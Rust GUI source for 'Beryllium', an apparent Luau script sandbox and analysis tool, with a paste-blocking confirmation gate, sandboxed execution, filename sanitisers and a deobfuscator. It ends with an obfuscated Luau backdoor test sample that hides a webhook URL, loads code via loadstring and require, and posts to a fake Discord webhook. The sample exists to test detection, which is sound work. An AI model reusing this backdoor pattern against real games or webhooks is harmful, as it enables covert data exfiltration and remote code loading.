                            self.replay_boot_animation();
                        }
                    });
            });
}

#[allow(clippy::too_many_lines)]
    fn render_friction_gate_modal(&mut self, ctx: &egui::Context) {
        let Some(modal) = self.bridge_hub.friction().active_modal() else {
            self.friction_last_ticket_id = None;
            return;
        };

        let is_new_ticket = self.friction_last_ticket_id != Some(modal.ticket_id);
        if is_new_ticket {
            self.friction_last_ticket_id = Some(modal.ticket_id);
            self.friction_phrase_draft = modal.phrase_text.clone();
            self.friction_remember_session = false;
        }

        // Full-screen dimmed click-catcher behind modal
        let screen_rect = ctx.content_rect();
        egui::Area::new(egui::Id::unique("beryllium_friction_backdrop"))
            .order(Order::Foreground)
            .fixed_pos(screen_rect.min)
            .show(ctx, |ui| {
                let (_r, _) = ui.allocate_exact_size(screen_rect.size(), Sense::click());
                ui.painter().rect_filled(
                    screen_rect,
                    CornerRadius::ZERO,
                    Color32::from_rgba_unmultiplied(6, 7, 10, 190),
                );
            });

        egui::Area::new(egui::Id::unique("beryllium_friction_modal"))
            .order(Order::Foreground)
            .anchor(Align2::CENTER_CENTER, Vec2::ZERO)
            .show(ctx, |ui| {
                let card = Frame::NONE
                    .fill(Color32::from_rgba_unmultiplied(15, 17, 22, 248))
                    .stroke(Stroke::new(1.5, self.theme.term_warning))
                    .corner_radius(CornerRadius::same(14))
                    .inner_margin(Margin::same(22))
                    .show(ui, |ui| {
                        ui.set_width(510.0);

                        ui.horizontal(|ui| {
                            let (ir, _) =
                                ui.allocate_exact_size(Vec2::splat(20.0), Sense::hover());
                            theme::paint_vector_icon(
                                ui.painter(),
                                ir.center(),
                                18.0,
                                VectorIcon::Shield,
                                self.theme.term_warning,
                            );
                            ui.label(
                                RichText::new(modal.title)
                                    .strong()
                                    .size(16.0)
                                    .color(self.theme.text_primary),
                            );
                        });
                        ui.add_space(8.0);

                        ui.label(
                            RichText::new(modal.prompt)
                                .size(13.0)
                                .color(self.theme.text_primary),
                        );
                        ui.add_space(10.0);

                        if !modal.details.is_empty() {
                            Frame::NONE
                                .fill(Color32::from_rgba_unmultiplied(10, 11, 15, 225))
                                .stroke(Stroke::new(1.0, self.theme.specular_border))
                                .corner_radius(CornerRadius::same(8))
                                .inner_margin(Margin::same(10))
                                .show(ui, |ui| {
                                    ui.set_width(ui.available_width());
                                    for line in &modal.details {
                                        ui.label(
                                            RichText::new(format!("• {line}"))
                                                .font(FontId::new(11.5, FontFamily::Monospace))
                                                .color(self.theme.term_info),
                                        );
                                    }
                                });
                            ui.add_space(10.0);
                        }

                        ui.label(
                            RichText::new(modal.sandbox_notice)
                                .size(11.5)
                                .color(self.theme.term_success),
                        );
                        ui.add_space(12.0);

                        match modal.stage {
                            FrictionStage::Stage1RiskDisclosure => {
                                ui.horizontal(|ui| {
                                    let cancel_resp = theme::icon_button(
                                        ui,
                                        &self.theme,
                                        VectorIcon::Close,
                                        Some("Cancel"),
                                        "Abort and keep target blocked (default)",
                                        true,
                                    );
                                    if is_new_ticket
                                        && modal.default_focus == DefaultFocusButton::Cancel
                                    {
                                        cancel_resp.request_focus();
                                    }
                                    if cancel_resp.clicked() {
                                        self.bridge_hub.friction().cancel(modal.ticket_id);
                                        self.pending_friction_action = None;
                                    }

                                    ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                                        if theme::icon_button(
                                            ui,
                                            &self.theme,
                                            VectorIcon::Check,
                                            Some("OK"),
                                            "Proceed to Stage 2 phrase confirmation",
                                            false,
                                        )
                                        .clicked()
                                        {
                                            self.bridge_hub
                                                .friction()
                                                .accept_stage1(modal.ticket_id);
                                            self.friction_phrase_draft.clear();
                                        }
                                    });
                                });
                            }
                            FrictionStage::Stage2PhraseConfirmation => {
                                let paste_detected = ctx.input(|i| {
                                    i.events
                                        .iter()
                                        .any(|ev| matches!(ev, egui::Event::Paste(_)))
                                        || (i.modifiers.command
                                            && i.key_pressed(egui::Key::V))
                                });
                                if paste_detected {
                                    self.bridge_hub
                                        .friction()
                                        .notify_stage2_paste_blocked(modal.ticket_id);
                                    self.friction_phrase_draft.clear();
                                }

                                let edit_resp = ui.add(
                                    TextEdit::singleline(&mut self.friction_phrase_draft)
                                        .desired_width(f32::INFINITY)
                                        .font(FontId::new(13.0, FontFamily::Monospace))
                                        .hint_text("Type: I understand"),
                                );
                                if edit_resp.changed() && !paste_detected {
                                    let _ = self.bridge_hub.friction().update_stage2_input(
                                        modal.ticket_id,
                                        &self.friction_phrase_draft,
                                    );
                                    if let Some(updated) =
                                        self.bridge_hub.friction().active_modal()
                                    {
                                        self.friction_phrase_draft = updated.phrase_text;
                                    }
                                }

                                if let Some(err_msg) = modal.phrase_error {
                                    ui.add_space(4.0);
                                    ui.label(
                                        RichText::new(err_msg)
                                            .size(11.5)
                                            .color(self.theme.term_error),
                                    );
                                }

                                ui.add_space(8.0);
                                theme::liquid_switch(
                                    ui,
                                    &self.theme,
                                    "friction_remember_sw",
                                    "Allow for this session",
                                    &mut self.friction_remember_session,
                                    "Remember clearance for this exact SHA-256 / endpoint during this session",
                                );
                                ui.add_space(10.0);

                                ui.horizontal(|ui| {
                                    if theme::icon_button(
                                        ui,
                                        &self.theme,
                                        VectorIcon::Close,
                                        Some("Cancel"),
                                        "Abort execution",
                                        false,
                                    )
                                    .clicked()
                                    {
                                        self.bridge_hub.friction().cancel(modal.ticket_id);
                                        self.pending_friction_action = None;
                                    }

                                    ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                                        let can_unlock = self
                                            .bridge_hub
                                            .friction()
                                            .active_modal()
                                            .is_some_and(|m| m.can_unlock);
                                        ui.add_enabled_ui(can_unlock, |ui| {
                                            if theme::icon_button(
                                                ui,
                                                &self.theme,
                                                VectorIcon::Shield,
                                                Some("Unlock & Run (Sandboxed)"),
                                                "Run inside mandatory OS-kernel sandbox",
                                                can_unlock,
                                            )
                                            .clicked()
                                                && let Some(permit) = self
                                                    .bridge_hub
                                                    .friction()
                                                    .confirm_stage2(
                                                        modal.ticket_id,
                                                        self.friction_remember_session,
                                                    )
                                            {
                                                debug_assert!(permit.kernel_sandbox_enforced());
                                                if let Some((tid, action)) =
                                                    self.pending_friction_action.take()
                                                    && tid == modal.ticket_id
                                                {
                                                    match action {
                                                        PendingFrictionAction::RunLuau(src) => {
                                                            self.dispatch_exec(src);
                                                        }
                                                        PendingFrictionAction::InspectBinaryCleared(path) => {
                                                            self.push_term(
                                                                TermKind::Success,
                                                                format!(
                                                                    "[GATE] Tier 3 clearance granted for {} (kernel sandbox enforced).",
                                                                    path.display()
                                                                ),
                                                            );
                                                        }
                                                    }
                                                }
                                            }
                                        });
                                    });
                                });
                            }
                            FrictionStage::Unlocked | FrictionStage::Denied => {}
                        }
                    });

                theme::paint_liquid_glass_chrome(
                    ui.painter(),
                    card.response.rect,
                    CornerRadius::same(14),
                    &self.theme,
                );
            });
    }
}

impl eframe::App for BerylliumApp {
    fn clear_color(&self, _visuals: &egui::Visuals) -> [f32; 4] {
        self.theme.bg_base.to_normalized_gamma_f32()
    }

    fn ui(&mut self, ui: &mut egui::Ui, _frame: &mut eframe::Frame) {
        self.drain_worker_events();
        self.poll_bridge_hub(ui.ctx());
        self.tick_auto_save(ui.ctx());
        self.update_parallax_and_telemetry(ui.ctx());

        if !self.boot_complete {
            let elapsed = self.boot_started.elapsed().as_secs_f32();
            if elapsed < BOOT_DURATION_SECS {
                self.render_boot_screen(ui, elapsed);
                self.render_friction_gate_modal(ui.ctx());
                theme::paint_cursor_highlight_overlay(ui.ctx(), self.liquid_sheen, &self.theme);
                return;
            }
            self.boot_complete = true;
            self.main_entered_at = Some(Instant::now());
        }

        let win_opacity = self.current_window_opacity(ui.ctx());
        theme::paint_parallax_glass_backdrop(
            &ui.ctx().layer_painter(LayerId::background()),
            ui.max_rect(),
            self.parallax_current,
            &self.theme,
            win_opacity,
        );

        self.render_titlebar(ui);
        self.render_statusbar(ui);
        self.render_sidebar(ui);
        self.render_central_view(ui);

        if self.debug_mode {
            self.render_debug_hud(ui.ctx());
        }

        theme::paint_cursor_highlight_overlay(ui.ctx(), self.liquid_sheen, &self.theme);
    }
}

trait CodecShortLabel {
    fn label_short(self) -> &'static str;
}
impl CodecShortLabel for TransportCodec {
    fn label_short(self) -> &'static str {
        match self {
            Self::Auto => "Auto",
            Self::Lz4 => "LZ4",
            Self::Zstd(_) => "Zstd",
        }
    }
}

fn info_grid_row(
    ui: &mut egui::Ui,
    theme: &BerylliumTheme,
    key: &str,
    val: &str,
    val_col: Color32,
) {
    ui.label(
        RichText::new(format!("{key}:"))
            .size(11.0)
            .color(theme.text_muted),
    );
    ui.add(
        egui::Label::new(
            RichText::new(val)
                .size(11.0)
                .font(FontId::new(11.0, FontFamily::Monospace))
                .color(val_col),
        )
        .truncate(),
    );
    ui.end_row();
}

fn is_windows_reserved_stem(stem: &str) -> bool {
    matches!(
        stem.to_ascii_lowercase().as_str(),
        "con"
            | "prn"
            | "aux"
            | "nul"
            | "clock$"
            | "conin$"
            | "conout$"
            | "com1"
            | "com2"
            | "com3"
            | "com4"
            | "com5"
            | "com6"
            | "com7"
            | "com8"
            | "com9"
            | "lpt1"
            | "lpt2"
            | "lpt3"
            | "lpt4"
            | "lpt5"
            | "lpt6"
            | "lpt7"
            | "lpt8"
            | "lpt9"
    )
}

fn safe_workspace_child_name(filename: &str) -> Option<&str> {
    let trimmed = filename.trim();
    if trimmed.is_empty()
        || trimmed == "."
        || trimmed == ".."
        || trimmed.contains(['/', '\\', ':', '\0'])
        || trimmed.ends_with('.')
        || Path::new(trimmed).file_name().and_then(|n| n.to_str()) != Some(trimmed)
    {
        return None;
    }
    let stem = trimmed.split('.').next().unwrap_or(trimmed);
    if is_windows_reserved_stem(stem) {
        return None;
    }
    Some(trimmed)
}

fn sanitize_script_filename(title: &str) -> String {
    let leaf = Path::new(title)
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or(title);
    let mut safe_name: String = leaf
        .chars()
        .filter(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | '.' | ' '))
        .collect();
    safe_name = safe_name
        .trim_matches(|c: char| c == ' ' || c == '.')
        .to_owned();
    if safe_name.is_empty() {
        safe_name = "Untitled".to_owned();
    }
    let stem = safe_name.split('.').next().unwrap_or(&safe_name);
    if is_windows_reserved_stem(stem) {
        safe_name.insert_str(0, "script_");
    }
    if !safe_name.ends_with(".luau") && !safe_name.ends_with(".lua") && !safe_name.ends_with(".txt")
    {
        safe_name.push_str(".luau");
    }
    safe_name
}

fn parse_hex_bytes(input: &str) -> Result<Vec<u8>, String> {
    let mut out = Vec::new();
    for token in input.split_whitespace() {
        let clean = token.trim_start_matches("0x").trim_start_matches("0X");
        let byte = u8::from_str_radix(clean, 16)
            .map_err(|_| format!("invalid hex byte '{token}'"))?;
        out.push(byte);
    }
    Ok(out)
}

fn short_sha256_hex(source: &str) -> String {
    let d = Sha256::digest(source.as_bytes());
    format!(
        "{:02x}{:02x}{:02x}{:02x}{:02x}{:02x}{:02x}{:02x}",
        d[0], d[1], d[2], d[3], d[4], d[5], d[6], d[7]
    )
}

fn compute_line_col(text: &str, char_idx: usize) -> (usize, usize) {
    let mut line = 1usize;
    let mut col = 1usize;
    for ch in text.chars().take(char_idx) {
        if ch == '\n' {
            line += 1;
            col = 1;
        } else {
            col += 1;
        }
    }
    (line, col)
}

fn scan_workspace_scripts(ws_root: &Path) -> Vec<String> {
    let Ok(entries) = fs::read_dir(ws_root) else {
        return Vec::new();
    };
    let mut files: Vec<String> = entries
        .filter_map(Result::ok)
        .filter_map(|e| {
            let p = e.path();
            if p.is_file() {
                let name = e.file_name().to_string_lossy().into_owned();
                if (name.ends_with(".luau") || name.ends_with(".lua") || name.ends_with(".txt"))
                    && safe_workspace_child_name(&name).is_some()
                {
                    return Some(name);
                }
            }
            None
        })
        .collect();
    files.sort();
    files
}

#[allow(clippy::cast_precision_loss)]
fn paint_code_minimap(ui: &mut egui::Ui, source: &str, size: Vec2, theme: &BerylliumTheme) {
    let (rect, _resp) = ui.allocate_exact_size(size, Sense::hover());
    if !ui.is_rect_visible(rect) {
        return;
    }

    let p = ui.painter();
    p.rect_filled(
        rect,
        CornerRadius::same(6),
        Color32::from_rgba_unmultiplied(12, 14, 17, 155),
    );
    p.rect_stroke(
        rect,
        CornerRadius::same(6),
        Stroke::new(1.0, theme.specular_border),
        StrokeKind::Inside,
    );

    let max_rows = ((rect.height() - 10.0) / 3.0).max(1.0) as usize;
    let total_lines = source.lines().count().max(1);
    let step = (total_lines / max_rows).max(1);

    let mut row = 0usize;
    for (idx, line) in source.lines().enumerate() {
        if idx % step != 0 {
            continue;
        }
        if row >= max_rows {
            break;
        }
        let trimmed = line.trim();
        if !trimmed.is_empty() {
            let lead = line.len() - line.trim_start().len();
            let x0 = rect.left() + 5.0 + ((lead as f32) * 0.6).min(14.0);
            let bar_w = ((trimmed.len() as f32) * 0.85).clamp(4.0, rect.width() - 12.0);
            let y = rect.top() + 6.0 + (row as f32) * 3.0;
            let col = if trimmed.starts_with("--") {
                Color32::from_rgba_unmultiplied(102, 115, 110, 140)
            } else if trimmed.starts_with("local ") || trimmed.starts_with("function ") {
                Color32::from_rgba_unmultiplied(248, 109, 124, 175)
            } else if trimmed.contains("print(") || trimmed.contains('(') {
                Color32::from_rgba_unmultiplied(253, 251, 172, 175)
            } else {
                Color32::from_rgba_unmultiplied(204, 204, 204, 120)
            };
            p.line_segment(
                [Pos2::new(x0, y), Pos2::new(x0 + bar_w, y)],
                Stroke::new(1.5, col),
            );
        }
        row += 1;
    }
}

#[allow(clippy::too_many_lines)]
fn runtime_worker_loop(
    cmd_rx: &Receiver<WorkerCmd>,
    evt_tx: &Sender<WorkerEvent>,
    ctx: &egui::Context,
    firewall: Arc<CapabilityFirewall>,
) {
    let mut sandbox_opt =
        std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
            LuauSandbox::with_firewall(Arc::clone(&firewall))
        }))
        .ok()
        .and_then(Result::ok);

    while let Ok(cmd) = cmd_rx.recv() {
        match cmd {
            WorkerCmd::ExecuteSandbox(src) => {
                let res = match &sandbox_opt {
                    Some(sb) => {
                        match std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
                            sb.execute(&src, Duration::from_millis(500))
                        })) {
                            Ok(inner) => inner.map_err(|e| e.to_string()),
                            Err(_) => {
                                sandbox_opt = None;
                                Err("Sandbox VM panicked (VM cleared; reset VM to continue)"
                                    .to_owned())
                            }
                        }
                    }
                    None => Err("Sandbox failed to initialize".to_owned()),
                };
                let _ = evt_tx.send(WorkerEvent::SandboxDone(res));
            }
            WorkerCmd::ExecuteSuncSample(src) => {
                let res = match &sandbox_opt {
                    Some(sb) => {
                        match std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
                            sb.execute(&src, Duration::from_millis(500))
                        })) {
                            Ok(inner) => inner.map_err(|e| e.to_string()),
                            Err(_) => {
                                sandbox_opt = None;
                                Err("Sandbox VM panicked (reset VM to continue)".to_owned())
                            }
                        }
                    }
                    None => Err("Sandbox failed to initialize".to_owned()),
                };
                let _ = evt_tx.send(WorkerEvent::SuncSampleDone(res));
            }
            WorkerCmd::RunSuncBenchmark => {
                let res = match &sandbox_opt {
                    Some(sb) => {
                        match std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
                            sb.run_sunc_benchmark()
                        })) {
                            Ok(inner) => inner.map_err(|e| e.to_string()),
                            Err(_) => {
                                sandbox_opt = None;
                                Err("sUNC benchmark panicked (VM cleared)".to_owned())
                            }
                        }
                    }
                    None => Err("Sandbox failed to initialize".to_owned()),
                };
                let _ = evt_tx.send(WorkerEvent::SuncDone(res));
            }
            WorkerCmd::ResetSandbox => {
                let res = match LuauSandbox::with_firewall(Arc::clone(&firewall)) {
                    Ok(fresh) => {
                        let k_rep = fresh.kernel_report().clone();
                        sandbox_opt = Some(fresh);
                        Ok(k_rep)
                    }
                    Err(e) => Err(e.to_string()),
                };
                let _ = evt_tx.send(WorkerEvent::SandboxReset(res));
            }
            WorkerCmd::ProbeKernel => {
                if let Some(sb) = &mut sandbox_opt {
                    let report = sb.refresh_kernel_report().clone();
                    let verified = sb.verify_kernel_isolation().map(|_| ()).map_err(|e| e.to_string());
                    let _ = evt_tx.send(WorkerEvent::KernelProbed { report, verified });
                } else {
                    let report = crate::kernel_sandbox::probe_kernel_isolation();
                    let verified = if report.is_fully_capable() {
                        Ok(())
                    } else {
                        Err("Host does not enforce all kernel isolation layers".to_owned())
                    };
                    let _ = evt_tx.send(WorkerEvent::KernelProbed { report, verified });
                }
            }
            WorkerCmd::RunFirewallSelfTest => {
                let rep = firewall.run_self_test();
                let _ = evt_tx.send(WorkerEvent::FirewallSelfTest(rep));
            }
            WorkerCmd::FlushVfsToJail(script_hash) => {
                let res = match &sandbox_opt {
                    Some(sb) => sb
                        .flush_vfs_to_disk_jail(&script_hash)
                        .map_err(|e| e.to_string()),
                    None => Err("Sandbox not initialized".to_owned()),
                };
                let _ = evt_tx.send(WorkerEvent::VfsFlushed(res));
            }
            WorkerCmd::CheckOutboundUrl { url, method } => {
                let result = firewall
                    .check_outbound_http_resolved(&url, &method)
                    .map(|addrs| addrs.len())
                    .map_err(|e| e.to_string());
                let _ = evt_tx.send(WorkerEvent::OutboundUrlChecked { url, result });
            }
            WorkerCmd::AnalyzeSource(src) => {
                let report = analyzer::analyze_luau_source(&src);
                let _ = evt_tx.send(WorkerEvent::Analyzed(report));
            }
            WorkerCmd::Deobfuscate {
                origin_title,
                source,
                run_honeypot,
                opts,
            } => {
                let report = deobfuscator::deobfuscate_and_audit(&source, run_honeypot);
                let compiled = compiler::compile_luau(&report.clean_source, opts);
                let decompiled = match &compiled {
                    Ok(art) => decompiler::decompile_compressed(&art.payload, opts.codec)
                        .map_err(|e| e.to_string()),
                    Err(e) => Err(e.to_string()),
                };
                let _ = evt_tx.send(WorkerEvent::Deobfuscated {
                    origin_title,
                    report,
                    compile: compiled.map_err(|e| e.to_string()),
                    decompile: decompiled,
                });
            }
            WorkerCmd::CompileOnly { source, opts } => {
                let res = compiler::compile_luau(&source, opts).map_err(|e| e.to_string());
                let _ = evt_tx.send(WorkerEvent::Compiled(res));
            }
            WorkerCmd::CompileAndDecompile { source, opts } => {
                let compiled = compiler::compile_luau(&source, opts);
                let decompiled = match &compiled {
                    Ok(art) => decompiler::decompile_compressed(&art.payload, opts.codec)
                        .map_err(|e| e.to_string()),
                    Err(e) => Err(e.to_string()),
                };
                let _ = evt_tx.send(WorkerEvent::CompiledAndDecompiled {
                    compile: compiled.map_err(|e| e.to_string()),
                    decompile: decompiled,
                });
            }
            WorkerCmd::Minify {
                source,
                preserve_lines,
            } => {
                let res = compiler::minify_luau(&source, preserve_lines).map_err(|e| e.to_string());
                let _ = evt_tx.send(WorkerEvent::Minified(res));
            }
            WorkerCmd::Beautify(source) => {
                let pretty = compiler::beautify_luau(&source);
                let _ = evt_tx.send(WorkerEvent::Beautified(pretty));
            }
        }
        ctx.request_repaint();
    }
}

fn apply_hover_debug(ctx: &egui::Context, enabled: bool) {
    #[cfg(debug_assertions)]
    ctx.set_debug_on_hover(enabled);
    #[cfg(not(debug_assertions))]
    let _ = (ctx, enabled);
}

const HELLO_BERYLLIUM_SCRIPT: &str = "print(\"Hello, Beryllium!\")\n";

const SUNC_DEMO_SAMPLE: &str = concat!(
    "local exec, ver = identifyexecutor()\n",
    "print(\"Executor:\", exec, ver)\n\n",
    "local packed = lz4compress(\"Beryllium-sUNC-Check\")\n",
    "print(\"LZ4 Roundtrip:\", lz4decompress(packed, 20))\n\n",
    "local fn = loadstring(\"local damage = 42 local total = damage + 8 return damage, total\")\n",
    "print(\"Decompiler Output:\\n\" .. decompile(fn))\n",
);

const SAMPLE_OBFUSCATED_BACKDOOR: &str = concat!(
    "-- Safe Obfuscated Backdoor Audit Test Sample (runs only inside isolated Honeypot)\n",
    "local lIllIlIl = _0x10 + 0x20\n",
    "local _0x4f2a = game:GetService(\"Http\" .. \"Service\")\n",
    "local Il1I1lI = \"\\104\\116\\116\\112\\115://discord.com/api/webhooks/000000/fake-audit-test\"\n",
    "local __O0O0 = 1\n",
    "while true do\n",
    "    if __O0O0 == 1 then\n",
    "        if false then\n",
    "            print(\"dead opaque branch\")\n",
    "        end\n",
    "        __O0O0 = 2\n",
    "    elseif __O0O0 == 2 then\n",
    "        local unpacked = string.char(112, 114, 105, 110, 116, 40, 34, 85, 110, 112, 97, 99, 107, 101, 100, 34, 41)\n",
    "        loadstring(unpacked)()\n",
    "        break\n",
    "    end\n",
    "end\n",
    "if 5 == 5 then\n",
    "    pcall(require, 1234567890)\n",
    "    _0x4f2a:PostAsync(Il1I1lI, \"audit-ping\")\n",
    "end\n",
);